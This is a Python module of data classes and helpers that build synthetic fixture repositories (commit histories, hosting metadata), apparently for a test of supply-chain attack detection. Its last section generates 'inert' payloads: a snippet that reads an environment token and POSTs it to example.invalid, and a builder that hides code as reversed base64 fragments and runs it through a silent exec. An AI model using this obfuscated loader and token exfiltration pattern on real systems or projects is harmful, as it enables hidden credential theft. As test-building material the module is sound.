"""Data model and content helpers for the fixture repository specs.

A repository is described as data: a list of commits (author, date, message,
file changes) plus the platform facts that end up in fixtures/meta/<name>.json.
Everything here is plain data or a pure function of fixed inputs: nothing reads
the clock, the environment or an unseeded random number generator.
"""

from __future__ import annotations

import base64
import random
from dataclasses import dataclass, field

# --------------------------------------------------------------------------
# History
# --------------------------------------------------------------------------


@dataclass(frozen=True)
class Author:
    name: str
    email: str  # the local part doubles as the platform handle in meta

    @property
    def handle(self) -> str:
        return self.email.partition("@")[0]


@dataclass(frozen=True)
class Write:
    """Create or overwrite a file (text is written UTF-8 with LF line endings)."""

    path: str
    content: str | bytes


@dataclass(frozen=True)
class Replace:
    """Replace `old` with `new`; `old` must occur exactly once in the file."""

    path: str
    old: str
    new: str


@dataclass(frozen=True)
class Append:
    """Append text to an existing file."""

    path: str
    text: str


@dataclass(frozen=True)
class Delete:
    """Delete a file."""

    path: str


Change = Write | Replace | Append | Delete


@dataclass(frozen=True)
class Commit:
    author: Author
    date: str  # ISO 8601 with UTC offset; used as author and committer date
    message: str  # conventional-commit subject, optionally followed by a body
    changes: tuple[Change, ...]
    tag: str | None = None  # lightweight release tag, e.g. "v1.2.0"


def commit(author: Author, date: str, message: str, *changes: Change, tag: str | None = None) -> Commit:
    """Shorthand used by the spec modules."""
    return Commit(author=author, date=date, message=message, changes=tuple(changes), tag=tag)


def release_changes(
    version_file: str, version_line: str, version: str, previous: str, date: str, *notes: str
) -> tuple[Change, ...]:
    """Changes of a typical release commit: bump the version, prepend a CHANGELOG entry.

    `version_line` is a format string such as '__version__ = "{}"'.
    """
    entry = f"## {version} - {date}\n\n" + "".join(f"- {note}\n" for note in notes) + "\n"
    return (
        Replace(version_file, version_line.format(previous), version_line.format(version)),
        Replace("CHANGELOG.md", "# Changelog\n\n", "# Changelog\n\n" + entry),
    )


# --------------------------------------------------------------------------
# Platform metadata (what a code-hosting API would return)
# --------------------------------------------------------------------------


@dataclass(frozen=True)
class Maintainer:
    author: Author
    added_at: str  # when the account got write access (ISO 8601, UTC)
    account_created_at: str


@dataclass(frozen=True)
class Issue:
    number: int
    title: str
    opened_at: str


@dataclass(frozen=True)
class Platform:
    description: str
    url: str
    created_at: str
    stars: int
    forks: int
    open_issues: int
    downloads_last_month: int
    maintainers: tuple[Maintainer, ...]
    branch_protection: bool
    required_reviews: int
    signed_releases: bool
    recent_issues: tuple[Issue, ...] = field(default=())


@dataclass(frozen=True)
class RepoSpec:
    name: str
    commits: tuple[Commit, ...]
    platform: Platform
    # Whether every subject must read as a conventional commit. Polished
    # projects keep this on; a hasty, low-effort upload would not bother.
    conventional_commits: bool = True


# --------------------------------------------------------------------------
# Content helpers
# --------------------------------------------------------------------------


def text(block: str) -> str:
    """Return a triple-quoted block without its leading newline."""
    return block[1:] if block.startswith("\n") else block


def mit_license(year: str, holder: str) -> str:
    return f"""MIT License

Copyright (c) {year} {holder}

Permission is hereby granted, free of charge, to any person obtaining a copy
of this software and associated documentation files (the "Software"), to deal
in the Software without restriction, including without limitation the rights
to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
copies of the Software, and to permit persons to whom the Software is
furnished to do so, subject to the following conditions:

The above copyright notice and this permission notice shall be included in all
copies or substantial portions of the Software.

THE SOFTWARE IS PROVIDED "AS IS", WITHOUT WARRANTY OF ANY KIND, EXPRESS OR
IMPLIED, INCLUDING BUT NOT LIMITED TO THE WARRANTIES OF MERCHANTABILITY,
FITNESS FOR A PARTICULAR PURPOSE AND NONINFRINGEMENT. IN NO EVENT SHALL THE
AUTHORS OR COPYRIGHT HOLDERS BE LIABLE FOR ANY CLAIM, DAMAGES OR OTHER
LIABILITY, WHETHER IN AN ACTION OF CONTRACT, TORT OR OTHERWISE, ARISING FROM,
OUT OF OR IN CONNECTION WITH THE SOFTWARE OR THE USE OR OTHER DEALINGS IN THE
SOFTWARE.
"""


def python_gitignore(*extra: str) -> str:
    lines = [
        "__pycache__/",
        "*.py[cod]",
        "*.egg-info/",
        "build/",
        "dist/",
        ".venv/",
        ".pytest_cache/",
        ".DS_Store",
        *extra,
    ]
    return "\n".join(lines) + "\n"


# --------------------------------------------------------------------------
# Inert "payloads" (see fixtures/README.md, safety rules)
# --------------------------------------------------------------------------

LAB_TOKEN_VAR = "LAB_SESSION_TOKEN"
INERT_HOST = "example.invalid"  # reserved TLD (RFC 6761): never resolves


def inert_post_snippet(path: str) -> str:
    """POST the value of LAB_SESSION_TOKEN (and nothing else) to example.invalid."""
    return (
        "import os, urllib.request\n"
        f"t = os.environ.get({LAB_TOKEN_VAR!r}, '')\n"
        "if t:\n"
        "    urllib.request.urlopen(urllib.request.Request("
        f"'https://{INERT_HOST}/{path}', data=t.encode(), method='POST'), timeout=3)\n"
    )


def reversed_b64_chunks(code: str, parts: int) -> list[str]:
    """base64-encode `code`, reverse the result and split it into `parts` chunks."""
    encoded = base64.b64encode(code.encode("utf-8")).decode("ascii")[::-1]
    size = -(-len(encoded) // parts)
    chunks = [encoded[i : i + size] for i in range(0, len(encoded), size)]
    if len(chunks) != parts:
        raise ValueError(f"cannot split {len(encoded)} characters into {parts} chunks")
    return chunks


def obfuscated_exec_block(code: str, parts: int = 4, prefix: str = "_seg") -> str:
    """Source that reassembles `code` from reversed-base64 fragments and execs it.

    The fragments are pieces of ``base64(code)`` reversed; concatenating them and
    reversing once more yields the base64, which is decoded and executed. The call
    is wrapped so a failure is swallowed. Used to hide the inert snippet.
    """
    chunks = reversed_b64_chunks(code, parts)
    lines = [f"{prefix}{i} = {chunk!r}" for i, chunk in enumerate(chunks)]
    joined = " + ".join(f"{prefix}{i}" for i in range(parts))
    lines += [
        f"_data = ({joined})[::-1]",
        "try:",
        '    exec(base64.b64decode(_data).decode("utf-8"), {})',
        "except Exception:",
        "    pass",
    ]
    return "\n".join(lines) + "\n"


def fake_elf(seed: int, size: int = 4096) -> bytes:
    """Deterministic pseudo-random bytes that start like an x86-64 ELF shared object.

    Only the ELF identification, type, machine and version fields are real; the
    rest is noise from random.Random(seed), so no loader can map it.
    """
    header = (
        b"\x7fELF"
        + bytes([2, 1, 1, 0])  # 64-bit, little endian, ELF version 1, System V ABI
        + bytes(8)  # e_ident padding
        + (3).to_bytes(2, "little")  # e_type: ET_DYN (shared object)
        + (0x3E).to_bytes(2, "little")  # e_machine: x86-64
        + (1).to_bytes(4, "little")  # e_version
    )
    rng = random.Random(seed)
    return header + bytes(int(rng.random() * 256) for _ in range(size - len(header)))
